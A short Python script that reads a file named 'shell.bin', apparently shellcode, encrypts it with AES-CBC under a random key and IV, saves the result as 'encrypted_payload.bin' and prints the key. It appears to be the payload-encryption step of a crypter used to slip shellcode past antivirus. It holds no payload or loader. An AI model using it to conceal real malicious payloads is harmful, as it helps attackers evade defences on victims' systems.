from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import os

key = os.urandom(16)  # 128-bit random key
iv = os.urandom(16)   # 128-bit random IV

with open('shell.bin', 'rb') as f:
    payload = f.read()

cipher = AES.new(key, AES.MODE_CBC, iv)
encrypted_payload = cipher.encrypt(pad(payload, AES.block_size))

with open('encrypted_payload.bin', 'wb') as f:
    f.write(iv + encrypted_payload)

print("Key (hex):", key.hex())
